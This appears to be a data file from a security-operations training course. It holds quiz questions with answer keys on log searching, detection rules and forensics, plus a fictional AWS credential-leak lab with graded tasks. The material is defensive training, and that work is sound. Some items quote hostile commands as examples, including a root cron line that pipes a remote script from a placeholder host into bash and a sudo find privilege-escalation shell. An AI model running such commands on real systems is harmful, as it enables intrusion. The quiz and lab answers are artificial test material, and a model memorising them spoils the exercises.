          { q: 'Which SPL search lists the source IPs with the most failed Windows logons, highest first?', options: ['index=wineventlog EventCode=4625 | table count src_ip | dedup count', 'index=wineventlog EventCode=4625 | stats count by src_ip | sort - count', 'index=wineventlog EventCode=4625 | sort count by src_ip', 'index=wineventlog | where EventCode=4624 | top src_ip'], answer: 1, explain: 'Filter to 4625, count per source IP with stats, then sort descending with sort - count. The other options use the wrong event ID or misuse sort, table and dedup.' },
          { q: 'An analyst wants a line chart of failed logons per hour over the last day. Which command fits BEST?', options: ['eventstats count', 'stats count by _time', 'timechart span=1h count', 'chart count over host'], answer: 2, explain: 'timechart buckets events by _time; span=1h sets hourly buckets. stats count by _time would group by exact timestamp.' },
          { q: 'Which SPL detects possible password spraying by counting how many different accounts each source tried?', options: ['| stats dc(user) as accounts by src_ip | where accounts > 20', '| dedup user | stats count', '| stats count by src_ip, user | where count > 20 | sort - count', '| stats count by user | where count > 20'], answer: 0, explain: 'dc() is distinct count. Many distinct accounts from one source is the spraying shape; where filters on the threshold after stats.' },
          { q: 'A proxy log has no extracted user field, but the raw text contains "user=dlang". Which command extracts it at search time?', options: ['| lookup user_extract _raw OUTPUT user', '| fields user=_raw', '| eval user=if(like(_raw, "%user=%"), "user", null())', '| rex field=_raw "user=(?<user>\\w+)"'], answer: 3, explain: 'rex applies a regular expression with a named capture group to create a field at search time.' },
          { q: 'An analyst wants each alert\'s src_ip enriched with the asset owner and criticality from a CSV lookup named kestrel_assets. Which command does that?', options: ['| inputlookup kestrel_assets', '| lookup kestrel_assets ip AS src_ip OUTPUT owner criticality', '| inputlookup kestrel_assets append=t | table src_ip owner criticality', '| eval owner=kestrel_assets.owner, criticality=kestrel_assets.criticality'], answer: 1, explain: 'lookup matches a field in the events (src_ip, mapped to the lookup\'s ip column) and outputs the named columns into each event. inputlookup just reads the table.' },
          { q: 'In Splunk, what is the difference between an index and a sourcetype?', options: ['An index is where data is stored; a sourcetype describes the data\'s format so it is parsed correctly', 'A sourcetype is the place where data is stored on disk; an index tells Splunk how to parse the raw events', 'An index is a saved search; a sourcetype is the dashboard that displays it', 'They are the same thing'], answer: 0, explain: 'Indexes are storage (and access-control) containers. Sourcetypes tell Splunk how to parse a kind of data, such as WinEventLog:Security or aws:cloudtrail.' },
          { q: 'In Elastic Common Schema (ECS), which field holds a process\'s full command line?', options: ['winlog.event_data.Image', 'process.args_count', 'process.command_line', 'event.original'], answer: 2, explain: 'process.command_line is the ECS field. Normalizing to ECS lets one rule work across Sysmon, EDR and Linux sources.' },
          { q: 'Which Kibana KQL query finds failed Windows logons from outside the 10.0.0.0/8 range?', options: ['SELECT * WHERE event.code = 4625', 'event.code:4625 and not source.ip:10.0.0.0/8', 'EventCode=4625 NOT src_ip=10.*', 'event.code == 4625 | where source.ip != 10'], answer: 1, explain: 'Kibana KQL uses field:value with and, or, not, and supports CIDR notation on IP fields. EventCode=4625 NOT src_ip=10.* is SPL, the == and pipe version is not Kibana KQL syntax, and SELECT is SQL.' },
          { q: 'Which ES|QL query counts failed logons per source IP, highest first?', options: ['index=logs-* event.code=4625 | stats count by source.ip | sort - count', 'logs-* | where event.code == "4625" | summarize failures = count() by source.ip | sort by failures desc', 'SELECT COUNT(*) FROM logs GROUP BY ip', 'FROM logs-* | WHERE event.code == "4625" | STATS failures = COUNT(*) BY source.ip | SORT failures DESC'], answer: 3, explain: 'ES|QL pipes from FROM through WHERE, STATS ... BY and SORT. The index= ... | stats search is SPL, the summarize query is Kusto (Sentinel KQL), and SELECT ... GROUP BY is SQL.' },
          { q: 'In a Sigma rule, which section says which log the rule applies to, such as Windows process creation?', options: ['falsepositives', 'detection', 'condition', 'logsource'], answer: 3, explain: 'logsource (product, category, service) tells the converter which data the rule targets. detection holds the selections and condition combines them.' },
          { q: 'An analyst wrote a Sigma rule and needs a Splunk search from it. Which approach is standard?', options: ['Convert it with sigma-cli (pySigma) using the Splunk backend', 'Upload the YAML to Splunk as a lookup', 'Rename the file to .spl', 'Paste the YAML into the Splunk search bar, which reads Sigma natively'], answer: 0, explain: 'sigma-cli, built on pySigma, converts rules into backend queries, for example sigma convert -t splunk with a processing pipeline for field mapping.' },
          { q: 'A rule for "SQL injection pattern in URL" fires 900 times a day, almost all from KST-VSCAN-01 during approved scans. What is the BEST tuning action?', options: ['Exclude all internal source IPs from the rule permanently', 'Disable the rule', 'Add an exception for 10.20.5.40 scoped to this rule and the scan window', 'Raise the rule\'s severity so analysts work the scanner alerts faster each day'], answer: 2, explain: 'A narrow, documented exception removes the known benign source without blinding the rule to real attacks. Disabling it or excluding all internal IPs creates false negatives.' },
          { q: 'To cut noise, an engineer excludes every event where the process name is powershell.exe from a "suspicious encoded command" rule. What is the main risk?', options: ['The SIEM will run out of storage', 'It creates a blind spot for the very behavior the rule is meant to catch', 'It moves the noise into other PowerShell rules and raises their false positives', 'Nothing, because encoded PowerShell is always caught by other rules'], answer: 1, explain: 'An over-broad exclusion silences true positives. Good tuning excludes specific known-good combinations (parent, signer, exact command), never a whole technique.' },
          { q: 'Which Wireshark display filter shows only HTTP POST requests?', options: ['http contains post only', 'ip.proto == http', 'http.request.method == "POST"', 'tcp.port == POST'], answer: 2, explain: 'http.request.method is the field and == compares it. POST requests are where uploads and many C2 check-ins happen.' },
          { q: 'Which Zeek log holds the TLS server name (SNI) a client asked for?', options: ['ssl.log', 'files.log', 'conn.log', 'dns.log'], answer: 0, explain: 'ssl.log records TLS handshakes, including server_name (SNI), version and certificate details. conn.log has only the connection summary.' },
          { q: 'Zeek conn.log shows 10.10.20.31 connecting to 198.51.100.152:443 every 300 seconds, plus or minus 3, for 9 hours, each connection about 450 bytes out and 300 bytes in. What is the MOST likely explanation?', options: ['A port scan', 'A large file download', 'Software update check by a browser', 'Command-and-control beaconing'], answer: 3, explain: 'Highly regular intervals, small uniform sizes and one rare external destination are the beacon signature. Confirm by checking the destination\'s reputation and the process that owns the connection.' },
          { q: 'In Zeek conn.log, one internal host has 4,000 connections to many different internal IPs on ports 22, 445 and 3389, almost all with conn_state S0. What does S0 indicate here?', options: ['Connections that completed the handshake and then closed normally', 'Connection attempts with no reply, consistent with scanning', 'Encrypted sessions', 'Connections rejected with a reset'], answer: 1, explain: 'S0 means a SYN was seen with no reply. Thousands of unanswered attempts across hosts and ports is internal scanning (T1046). REJ would indicate resets.' },
          { q: 'In the Suricata rule alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"Kestrel gate.php check-in"; flow:established,to_server; http.uri; content:"/gate.php"; sid:9000101; rev:1;), what does flow:established,to_server do?', options: ['Limits matching to established sessions in the client-to-server direction', 'Blocks established sessions going to the server', 'Sets the alert priority', 'Matches only established sessions in the server-to-client direction (the responses)'], answer: 0, explain: 'flow restricts the rule to established connections and to traffic going to the server, so it inspects requests, not responses. alert (not drop) means it only alerts.' },
          { q: 'DNS logs show one host making thousands of TXT queries to random-looking 50-character subdomains of a single rare domain. What should the analyst suspect?', options: ['A DNS cache poisoning attack against Kestrel', 'A misconfigured DHCP server', 'DNS tunneling for C2 or exfiltration', 'Normal CDN behavior'], answer: 2, explain: 'Long, high-entropy subdomains in high volume, especially with TXT records, to one domain is DNS tunneling (T1071.004), used to carry data inside queries.' },
          { q: 'An email from billing@kestre1-mfg.example passes SPF, DKIM and DMARC. What does that prove?', options: ['The email is safe to release from quarantine', 'The message came from servers authorized by kestre1-mfg.example, a domain the attacker may own', 'The email came from Kestrel\'s own mail servers, because DMARC passed for the visible sending domain', 'The attachment has no malware, because DKIM signs the message body'], answer: 1, explain: 'Authentication checks prove the message is legitimate for the domain in the From address, not that the domain is trustworthy. A lookalike domain owned by an attacker can pass everything.' },
          { q: 'When reading Received headers to find where an email entered the internet, where should the analyst start?', options: ['The Subject line', 'The Reply-To header', 'The top Received header, added last by Kestrel\'s own server', 'The bottom Received header, added first near the origin'], answer: 3, explain: 'Each mail server adds a Received header at the top, so the oldest one, closest to the sender, is at the bottom. Read bottom to top, and remember that headers below the first trusted server can be forged.' },
          { q: 'From: payroll@kestrelmfg.example. SPF passes for bounce.bulk-mailer.example (the Return-Path domain). There is no DKIM signature. Kestrel publishes DMARC p=reject. What happens?', options: ['DMARC is not evaluated without DKIM', 'The message is delivered with a warning, because p=reject applies only to DKIM failures', 'DMARC passes because SPF passed for the Return-Path domain', 'DMARC fails: the SPF domain does not align with the From domain and there is no aligned DKIM'], answer: 3, explain: 'DMARC needs SPF or DKIM to pass for a domain aligned with the visible From domain. bulk-mailer.example is not aligned with kestrelmfg.example, so DMARC fails and p=reject tells receivers to reject it.' },
          { q: 'A user reports a suspicious attachment. What is the safest FIRST analysis step?', options: ['Calculate its hash and check reputation before any execution', 'Email it to the whole SOC for opinions', 'Upload it to a public sandbox even if it may contain Kestrel data', 'Open it on your workstation to see what it does'], answer: 0, explain: 'Hash lookup is passive, fast and safe. Execution belongs in an isolated sandbox, and uploading files that may contain company data to public services is a data leak.' },
          { q: 'A YARA rule\'s condition is: uint16(0) == 0x5A4D and 2 of ($s*). When does it match?', options: ['Any PDF with two strings', 'Any file that contains at least two of the $s strings, in any format', 'A file starting with the MZ header (a Windows executable) that contains at least two of the $s strings', 'Only files exactly 0x5A4D (23,117) bytes long that contain at least two of the $s strings defined in the rule'], answer: 2, explain: 'uint16(0) == 0x5A4D checks the first two bytes for "MZ" (little-endian), the signature of a Windows PE file. 2 of ($s*) requires at least two of the strings whose names start with $s.' },
          { q: 'Why does an analyst write a URL as hxxps://pay-portal[.]example/login in a ticket?', options: ['To encrypt it', 'To defang it so nobody clicks it by accident and tools do not auto-link it', 'Because ticket systems strip the colon and slashes from stored URLs', 'To hide it from the SIEM'], answer: 1, explain: 'Defanging prevents accidental clicks and automatic link previews that could fetch a malicious page.' },
          { q: 'A sample does nothing in the sandbox for its 5-minute run. Static analysis shows it calls Sleep for 600 seconds and checks for virtual machine artifacts. What should the analyst conclude?', options: ['The file is a document, so the sandbox needs Office installed to run it', 'The sample is benign, because no network or file activity was seen', 'The sample likely evades sandboxes; an empty report is not proof it is safe', 'The sandbox is broken'], answer: 2, explain: 'Long sleeps and VM checks are sandbox evasion. Extend the run, use a different environment, or rely on static findings and reputation.' },
          { q: 'Sandbox output: the sample reads %LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data, then POSTs a zip file to an external host. Which technique fits BEST?', options: ['T1555.003 Credentials from Web Browsers', 'T1053.005 Scheduled Task', 'T1560.001 Archive Collected Data: Archive via Utility', 'T1566.002 Spearphishing Link'], answer: 0, explain: 'Login Data is Chrome\'s saved-password database. Reading it is the info-stealer behavior T1555.003, followed by exfiltration over the C2 channel.' },
          { q: 'Autoruns shows HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run value "Updater" pointing to C:\\Users\\jkim\\AppData\\Roaming\\upd\\updater.exe, unsigned, first seen yesterday. Which technique is this?', options: ['T1543.003 Windows Service', 'T1053.005 Scheduled Task', 'T1546.003 Event Triggered Execution: WMI Event Subscription', 'T1547.001 Registry Run Keys / Startup Folder'], answer: 3, explain: 'A Run key value launching an unsigned program from AppData at every logon is T1547.001.' },
          { q: 'Which two Autoruns options cut noise the most when hunting for malicious entries?', options: ['Check VirusTotal only', 'Hide Microsoft entries and Verify code signatures', 'Show empty locations and Include hidden files', 'Sort by name and Export as XML'], answer: 1, explain: 'Hiding signed Microsoft entries and verifying signatures leaves the third-party and unsigned items, where malware usually sits. VirusTotal lookups help as a third filter.' },
          { q: 'In Velociraptor, what is a hunt?', options: ['Running an artifact (a VQL collection) across many endpoints at once and gathering the results', 'A packet capture on one host', 'A Sigma rule converted to VQL and scheduled against the SIEM', 'A live shell session the analyst opens on one endpoint at a time to run VQL queries interactively'], answer: 0, explain: 'A hunt schedules an artifact across a set of clients, such as every Windows host, so the analyst can search the fleet for one indicator or persistence location.' },
          { q: 'auth.log on KST-WEB-01 shows 1,900 lines "Failed password for invalid user ... from 192.0.2.90" over 40 minutes, then "Accepted password for deploy from 192.0.2.90 port 51544 ssh2". What happened?', options: ['A local sudo failure', 'A failed brute-force attack, since the invalid users were rejected', 'A successful SSH brute-force login to the deploy account', 'A key-based login by an administrator'], answer: 2, explain: 'Many failures followed by an Accepted password from the same IP means the guessing succeeded. Treat deploy as compromised and look at what it did next.' },
          { q: 'A new file /etc/cron.d/sysupdate contains: * * * * * root curl -s http://203.0.113.58/u.sh | bash. What is it?', options: ['Normal unattended-upgrades configuration that checks for package updates', 'Cron persistence that downloads and runs a script as root every minute', 'A logrotate job that compresses the web logs every minute', 'A firewall rule'], answer: 1, explain: 'Cron running a remote script through bash as root every minute is persistence and remote execution (T1053.003).' },
          { q: 'On a Linux web server, auditd shows www-data running /bin/sh -c "id; uname -a" with the parent php-fpm. What is the MOST likely cause?', options: ['The administrator testing sudo rules for the www-data account', 'A cron job', 'A routine PHP-FPM health check that runs id and uname', 'A web shell or command injection in the PHP application'], answer: 3, explain: 'The web server account spawning a shell running discovery commands is the Linux web shell or command injection pattern (T1505.003 or T1190).' },
          { q: 'sudo -l for the user deploy shows (root) NOPASSWD: /usr/bin/find. Why is this a privilege escalation risk?', options: ['It only lets deploy search for files, which cannot change anything', 'NOPASSWD only removes the sudo log entry, not the permission check', 'find cannot run as root', 'find can run commands with -exec, so deploy can start a root shell'], answer: 3, explain: 'find -exec runs any command, so sudo find . -exec /bin/sh \\; gives a root shell. GTFOBins lists binaries like this.' },
          { q: 'What does the auditd rule -w /etc/passwd -p wa -k passwd_changes do?', options: ['Records writes and attribute changes to /etc/passwd, tagged with the key passwd_changes', 'Deletes /etc/passwd when changed', 'Records only reads and executions of /etc/passwd by any user, tagged with the key passwd_changes', 'Blocks writes to /etc/passwd and alerts with the key passwd_changes'], answer: 0, explain: '-w watches a path, -p wa logs writes and attribute changes, and -k tags matching records so ausearch -k passwd_changes finds them. Audit rules record; they do not block.' },
          { q: 'Sysmon event 13 shows HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefendHelper\\ImagePath set to C:\\ProgramData\\svc\\helper.exe, followed by System event 7045 for the same service. What is this?', options: ['A registry Run key set for persistence (T1547.001)', 'A Windows Defender platform update installing a helper service', 'A new service created for persistence (T1543.003)', 'A scheduled task'], answer: 2, explain: 'A new service with an ImagePath in ProgramData, a name imitating Defender, and a 7045 install event is Windows service persistence. Check the binary\'s signature and hash.' },
          { q: 'During an active investigation, an analyst wants to see whether the attacker is still on a host without alerting them. What is the BEST approach?', options: ['Immediately reboot the host to end any attacker session', 'Quietly collect volatile data and logs with the EDR or Velociraptor before any visible action', 'Email the user to ask', 'Delete the suspicious files and kill the attacker\'s processes first so they lose their tools and access'], answer: 1, explain: 'Quiet collection preserves volatile evidence and avoids tipping off the attacker. Visible actions come after scoping, as part of a coordinated containment.' },
          { q: 'Order of volatility: which should be collected FIRST from a live compromised Windows host?', options: ['Printed network diagrams and documentation', 'A full image of the system disk', 'Memory, running processes and network connections', 'Archived backups and the last restore point'], answer: 2, explain: 'Memory and live state disappear on shutdown, so they are collected first; disk and backups persist.' },
          { q: 'Sysmon event 1 shows rundll32.exe with CommandLine rundll32.exe C:\\Users\\Public\\x.dll,Start and parent excel.exe. What does this suggest?', options: ['A malicious DLL executed through a signed Windows binary (T1218.011)', 'A Windows Update', 'A printer driver install started from the Print dialog', 'Normal Office add-in loading through the rundll32 host process at startup'], answer: 0, explain: 'rundll32 running a DLL from C:\\Users\\Public, launched by Excel, is System Binary Proxy Execution: Rundll32. Attackers use signed binaries to run code past allow-lists.' },
          { q: 'Which statement BEST describes a false negative?', options: ['Benign activity that generated no alert', 'An alert that fired for authorized activity', 'An alert that fired, but the activity it describes did not happen', 'Malicious activity that happened and generated no alert'], answer: 3, explain: 'A false negative is a missed attack. It is the most dangerous outcome because nobody is looking, which is why hunting exists.' }
        ]
      },
      submit: {
        prompt: 'Write a one-paragraph executive summary of the midterm practical for Kestrel\'s CIO: what happened, when (CST), what data left, how the attacker got in and moved, and the two most important next steps. No event IDs or jargon.',
        minWords: 100,
        rubric: ['Accurate: phishing attachment, file server, engineering drawings, about 440 MB', 'Times given in CST', 'Readable by a non-technical executive', 'Two concrete, prioritized next steps']
      }
    },
    {
      n: 4,
      title: 'Scenario "Keys to the kingdom"',
      summary: 'Leaked AWS keys lead to a backdoor user and crypto-mining. Scope, contain, prevent.',
      learn: { html: `
<p>Monday you traced one leaked key that was mostly stopped by its own limited permissions. Today's key is worse: it belongs to the CI/CD pipeline, and the pipeline was given broad IAM and EC2 rights "so Terraform can do its job." When an attacker gets a key like that, the incident stops being about one credential and becomes about the whole account. This short lesson covers how to scope it, the order to contain it in, and how to keep it from happening again.</p>

<h4>Scope: the blast radius of a cloud identity</h4>
<p>An identity with IAM write permissions can create more identities. So scoping is a loop, not a single search:</p>
<ol>
<li>Start with the leaked key. List every call it made from outside known IPs, in every region.</li>
<li>For every identity it created or changed (<code>CreateUser</code>, <code>CreateAccessKey</code>, <code>CreateLoginProfile</code>, <code>AttachUserPolicy</code>, <code>PutUserPolicy</code>, <code>UpdateAssumeRolePolicy</code>, <code>CreateRole</code>), read <code>responseElements</code> to get the new key IDs and ARNs.</li>
<li>Repeat step 1 for each new identity and key. Attackers switch to their backdoor as soon as it exists, so most of the damage is often done by the second identity, not the first.</li>
<li>List every resource created: instances (<code>RunInstances</code> returns instance IDs), key pairs (<code>CreateKeyPair</code>), security groups, Lambda functions, snapshots shared out.</li>
<li>Check every region. Attackers launch miners in regions the victim never uses, because nobody looks there and GuardDuty is often off there.</li>
</ol>
<p>The quiet trick to watch for is <code>CreateAccessKey</code> on an <em>existing</em> user. A responder who deletes the obvious backdoor user and rotates the leaked key can still leave the attacker a working key on an admin account that looks perfectly normal in the console. Each IAM user can have two access keys; an admin who suddenly has two, one created at night from an unknown IP, is a finding.</p>

<h4>When the trail goes quiet</h4>
<p>A <code>StopLogging</code> call stops a trail from recording. If Kestrel relied on that one trail, the SOC would be blind from that moment. Kestrel also has an <strong>organization trail</strong>, <code>kestrel-org-trail</code>, created in the management account and delivered to a bucket in a separate security account. A member account cannot stop or delete it, which is why today's export still shows everything after the attacker stopped the account's own trail. If you ever see a gap in CloudTrail, check whether a trail was stopped (<code>StopLogging</code>), deleted (<code>DeleteTrail</code>), redirected (<code>UpdateTrail</code>) or narrowed (<code>PutEventSelectors</code>) before assuming nothing happened.</p>

<h4>Containment, in order</h4>
<table>
<tr><th>Step</th><th>Action</th><th>Why this order</th></tr>
<tr><td>1</td><td>Deactivate every attacker-usable key: the leaked key, the backdoor user's key, and any key the attacker added to an existing user.</td><td>Stops new API calls. Deactivation is reversible, so do it before you are sure the CI pipeline has a replacement.</td></tr>
<tr><td>2</td><td>Disable the backdoor user's console access (delete the login profile) and attach an explicit deny-all policy to it. Keep the user for evidence until the investigation ends.</td><td>A deny-all stops anything you missed, and explicit Deny always wins.</td></tr>
<tr><td>3</td><td>Restart logging (<code>StartLogging</code>) and confirm the trail is delivering.</td><td>You need eyes for the rest of the response.</td></tr>
<tr><td>4</td><td>Snapshot one mining instance's volume for evidence, then stop all the attacker's instances. They may have termination protection on; turn it off before terminating.</td><td>Stopping ends the cost and the mining. The snapshot keeps the miner and its configuration for analysis.</td></tr>
<tr><td>5</td><td>Delete attacker key pairs and security groups; revoke active sessions on any role the attacker could have assumed (the IAM console's "Revoke active sessions" adds a policy that denies tokens issued before now).</td><td>Removes footholds that do not depend on the keys.</td></tr>
<tr><td>6</td><td>Hunt once more across all regions for anything created during the window, then hand over to recovery.</td><td>The scoping loop, one last time, with the attacker locked out.</td></tr>
</table>
<p>Coordinate step 1 with the owner of the CI pipeline: deactivating its key will break deployments. That is acceptable during an active compromise, but someone must know before production deploys fail.</p>

<h4>Prevent: what goes in the "fix" half of the ticket</h4>
<ul>
<li><strong>No long-term keys for pipelines.</strong> Modern CI/CD systems can use OpenID Connect (OIDC) federation to assume an IAM role and get short-lived <code>ASIA</code> credentials per job. There is nothing to leak.</li>
<li><strong>Least privilege.</strong> A deploy role needs to push an image and update a service, not create IAM users.</li>
<li><strong>Service control policies (SCPs)</strong> in AWS Organizations set guardrails no account can override: deny every region Kestrel does not use with the <code>aws:RequestedRegion</code> condition, and deny <code>cloudtrail:StopLogging</code> and <code>cloudtrail:DeleteTrail</code> to everyone except a break-glass role.</li>
<li><strong>GuardDuty in every region,</strong> managed from a delegated administrator account.</li>
<li><strong>Secret scanning</strong> on code repositories and container images before they are published.</li>
<li><strong>Cost anomaly alerts and budgets.</strong> Today the first signal was the bill.</li>
<li><strong>Posture checks:</strong> a weekly Prowler run would have flagged an IAM user with admin-level permissions and a key older than 90 days.</li>
</ul>

<h4>The cloud incident ticket</h4>
<p>Your portfolio piece this week is a complete ticket for this incident, in the same structure you have used since week 1, with cloud-specific detail:</p>
<table>
<tr><th>Section</th><th>Cloud detail to include</th></tr>
<tr><td>Summary and severity</td><td>One sentence; P1 or P2 with a reason.</td></tr>
<tr><td>Affected identities and resources</td><td>Every user, key ID, region and instance ID, with the account ID.</td></tr>
<tr><td>Timeline</td><td>UTC and CST, from first outside use to detection.</td></tr>
<tr><td>Evidence</td><td>The CloudTrail eventName, time and key for each finding.</td></tr>
<tr><td>ATT&amp;CK</td><td>T1078.004, T1136.003, T1098.001, T1098.003 Additional Cloud Roles, T1685.002, T1578.002, T1496.</td></tr>
<tr><td>Containment and recovery</td><td>The ordered steps above, adapted to what you found.</td></tr>
<tr><td>Root cause and prevention</td><td>How the key leaked, why it was so powerful, and the controls that stop a repeat.</td></tr>
</table>
<div class="callout"><strong>Exam tip:</strong> for a compromised cloud credential, the first containment action is to disable the credential, not to delete resources. And whenever an attacker had IAM write access, assume they created persistence until you have proven otherwise.</div>
` },
      lab: {
        title: 'Scenario: Keys to the kingdom',
        intro: `<p>Thursday 2027-03-04, 07:30 CST (13:30 UTC). AWS Cost Anomaly Detection emails the cloud team: EC2 spend in account 111122223333 is up about 1,900 percent since last night, in regions Kestrel does not use. GuardDuty (enabled in <code>us-east-2</code> only) has three findings from last night that nobody triaged. Dana Whitfield assigns the incident to you. You have the organization trail export from 21:00 UTC on March 3 to 13:30 UTC on March 4 (now), all regions, management events only. The account's own trail is not a source here; the organization trail is delivered to the security account.</p>
<p>Known good: the CI/CD pipeline uses IAM user <code>svc_portal_ci</code> from the build server behind Kestrel's egress IP 203.0.113.5 and deploys at about 14:30 UTC. Jordan Smith (<code>adm_jsmith</code>) has one access key, used by a script on the office network. Kestrel uses only <code>us-east-2</code> (plus <code>us-east-1</code> where global IAM and STS events land). Monday's leaked <code>anovak</code> key is Active again: Alex asked IT to turn it back on Tuesday while he hunts for an old script that might use it, and its deletion is still waiting on a change ticket.</p>
<p>Work in the Kestrel Cloud Console, which opens at 07:30 CST with the organization trail loaded, and use Kestrel Search on the same export when you want to count or group. The attacker checks on the miners about every 40 minutes and will use any credential that still works. Investigate first; tasks 9 to 11 have you test containment, and <strong>Restart scenario</strong> under Actions taken resets the account between tries.</p>`,
        tools: [
          { id: 'cloud', scenario: 'w08-keys', label: 'Open the Kestrel Cloud Console (Thursday)' }
        ],
        search: { datasets: ['w08-kestrel-org-cloudtrail-2027-03-03-04'], query: 'index=cloud sourcetype=aws:cloudtrail sourceIPAddress!=203.0.113.5 sourceIPAddress!="10.100.*" sourceIPAddress!=config.amazonaws.com | sort 0 _time | table _time, userIdentity.userName, userIdentity.accessKeyId, sourceIPAddress, awsRegion, eventName, errorCode', earliest: '03/03/2027:21:00:00', latest: '03/04/2027:13:30:01' },
        steps: [
          { text: 'Read the alerts below, then open the Cloud Console: GuardDuty findings, the IAM user list and the EC2 Global view. List every identity, key and IP they mention.', min: 4 },
          { text: 'In CloudTrail or Search, find the leaked svc_portal_ci key, its first call from outside 203.0.113.5, and every call after that from the attacker\'s IPs (task 1).', min: 7 },
          { text: 'Open the responseElements of every IAM write call to list each identity and access key the attacker created, and confirm them on the IAM user pages (tasks 2 to 4).', min: 9 },
          { text: 'Follow the backdoor identity: the trail it stopped, the regions it worked in and every RunInstances result. Count the miners in the EC2 Global view (tasks 5 to 8).', min: 10 },
          { text: 'Containment test: stop all the miners without touching any credential, advance the clock to 16:00 UTC and read CloudTrail (tasks 9 and 10). Then restart the scenario.', min: 7 },
          { text: 'Contain in order: deactivate every attacker-usable key (task 11), delete the backdoor user\'s console password (IAM user, Security credentials tab, Manage console access) and attach AWSDenyAll, start logging on the trail, then stop the miners. Advance to 16:30 UTC and confirm the miners stay stopped and nothing new appears in IAM.', min: 9 }
        ],
        files: [
          { name: 'kestrel-org-cloudtrail-2027-03-03_04.json', path: 'data/labs/w08/kestrel-org-cloudtrail-2027-03-03_04.json', note: 'Organization trail export to 13:30 UTC on March 4, all regions, 114 records, UTC.' }
        ],
        data: `<table>
<tr><th>Time (UTC)</th><th>Source</th><th>Alert</th></tr>
<tr><td>2027-03-03 22:31</td><td>GuardDuty us-east-2, Low</td><td><code>Stealth:IAMUser/CloudTrailLoggingDisabled</code>: a CloudTrail trail was stopped by an IAM user from 192.0.2.201</td></tr>
<tr><td>2027-03-03 22:33</td><td>GuardDuty us-east-2, Medium</td><td><code>Persistence:IAMUser/AnomalousBehavior</code>: unusual IAM user and access key creation by svc_portal_ci</td></tr>
<tr><td>2027-03-03 22:33</td><td>GuardDuty us-east-2, Low</td><td><code>Discovery:IAMUser/AnomalousBehavior</code>: unusual discovery API calls by svc_portal_ci</td></tr>
<tr><td>2027-03-04 13:30</td><td>AWS Cost Anomaly Detection</td><td>EC2 compute in us-west-2 and eu-west-1, about 1,900 percent above expected</td></tr>
</table>
<p>From the platform team: the kestrel-portal container image pushed to a public registry at 20:40 UTC on March 3 contained a <code>.env</code> file with the svc_portal_ci access key.</p>`,
        tasks: [
          { q: 'What is the access key ID of the leaked svc_portal_ci key?', accept: ['AKIA4KSTJ3XWN6QBR5ZY'], hint: 'It is the only key svc_portal_ci uses, both from 203.0.113.5 and from outside.', explain: 'AKIA4KSTJ3XWN6QBR5ZY. It is first used from outside at 21:47:12 UTC (GetCallerIdentity from 203.0.113.164, a Boto3 validator), 67 minutes after the image was pushed. The operator at 192.0.2.201 starts at 22:14:09. The pipeline is due to deploy with the same key from 203.0.113.5 at 14:31 on March 4: it was never disabled.' },
          { q: 'What is the name of the backdoor IAM user the attacker created?', accept: ['aws-support-ops', 'arn:aws:iam::111122223333:user/aws-support-ops'], hint: 'CreateUser, in us-east-1.', explain: 'aws-support-ops, created at 22:18:40 UTC by svc_portal_ci from 192.0.2.201. The name imitates an AWS support function to look harmless in a user list (T1136.003).' },
          { q: 'Which managed policy was attached to the backdoor user? Give the policy name.', accept: ['AdministratorAccess', 'arn:aws:iam::aws:policy/AdministratorAccess'], hint: 'AttachUserPolicy, requestParameters.policyArn.', explain: 'AdministratorAccess at 22:19:02: full control of the account. The attacker also gave the user a console password (CreateLoginProfile, 22:19:30) and an access key (AKIA4KSTV2PLM7HDQ3XA, 22:19:55).' },
          { q: 'Which existing IAM user received a new, attacker-created access key?', accept: ['adm_jsmith'], hint: 'There are two CreateAccessKey events. Read requestParameters.userName on both.', explain: 'adm_jsmith got key AKIA4KSTF6RYC2WZN7KB at 22:21:10, and the attacker tested it with GetCallerIdentity from 192.0.2.201 at 22:22:03. Deleting aws-support-ops alone would leave this key working on a real admin account (T1098.001). Jordan Smith\'s own key, AKIA4KSTD5MQX2VLC7NE, is the one used from 203.0.113.5.' },
          { q: 'Which CloudTrail trail did the attacker stop?', accept: ['kestrel-mgmt-trail', 'arn:aws:cloudtrail:us-east-2:111122223333:trail/kestrel-mgmt-trail'], hint: 'StopLogging, requestParameters.name.', explain: 'kestrel-mgmt-trail at 22:25:40 UTC, by aws-support-ops (T1685.002). The organization trail kept recording, which is why you can see everything after it. Restarting the account trail is a containment step.' },
          { q: 'How many EC2 instances did the attacker successfully launch in total?', accept: ['7', 'seven'], hint: 'Count instanceId values in responseElements of RunInstances calls without an errorCode.', explain: 'Seven: four in us-west-2 at 22:34:50 and three in eu-west-1 at 22:39:45, all c5.4xlarge with key pair ops-key and termination protection on. The ap-southeast-1 attempt for four p3.16xlarge GPU instances failed with Client.VcpuLimitExceeded.' },
          { q: 'In which region did the attacker launch the most instances?', accept: ['us-west-2', 'uswest2', 'us west 2', 'oregon'], hint: 'Compare the two successful RunInstances calls.', explain: 'us-west-2 (four instances). Neither us-west-2 nor eu-west-1 had GuardDuty enabled, so there were no CryptoCurrency findings: the bill was the first signal of the mining itself.' },
          { q: 'What instance type did the attacker launch successfully?', accept: ['c5.4xlarge'], hint: 'requestParameters.instanceType on the successful RunInstances calls.', explain: 'c5.4xlarge, a compute-optimized type with 16 vCPUs, typical for CPU mining such as Monero (T1496). The GPU request (p3.16xlarge) failed because the account had no vCPU quota for that family.' },
          { q: 'Stop all the miners without changing any credential, then advance the clock one hour. Which access key ID does the attacker use to start them again?', accept: ['AKIA4KSTV2PLM7HDQ3XA'], hint: 'CloudTrail, event name StartInstances, after your StopInstances calls.', explain: 'AKIA4KSTV2PLM7HDQ3XA, the backdoor user\'s key. The attacker checks the miners about every 40 minutes and simply starts stopped instances again. Stopping resources before removing the credentials that control them buys minutes, not containment.' },
          { q: 'In the same test, advance to 16:00 UTC. What IAM user does the attacker create at 15:47?', accept: ['aws-backup-agent', 'arn:aws:iam::111122223333:user/aws-backup-agent'], hint: 'CloudTrail, event name CreateUser. Which key signed it?', explain: 'aws-backup-agent, created with the still-active svc_portal_ci key AKIA4KSTJ3XWN6QBR5ZY and then given AdministratorAccess and its own access key. The leaked CI key is as dangerous as the backdoor user: every credential left working is a way back in.' },
